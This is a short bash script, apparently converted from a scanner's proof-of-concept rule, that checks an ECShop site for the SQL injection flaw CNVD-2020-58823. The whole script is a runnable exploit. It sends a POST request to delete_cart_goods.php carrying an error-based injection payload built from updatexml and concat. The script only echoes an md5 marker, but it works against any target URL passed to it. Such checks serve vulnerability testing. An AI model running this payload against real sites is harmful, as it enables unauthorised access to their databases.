#!/bin/bash
# Converted from pocs\ecshop-cnvd-2020-58823-sqli.yml

r1=$(( $RANDOM % (44800 - 40000) + 40000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/delete_cart_goods.php" "id=0||(updatexml(1,concat(0x7e,(select%20md5($r1)),0x7e),1))"
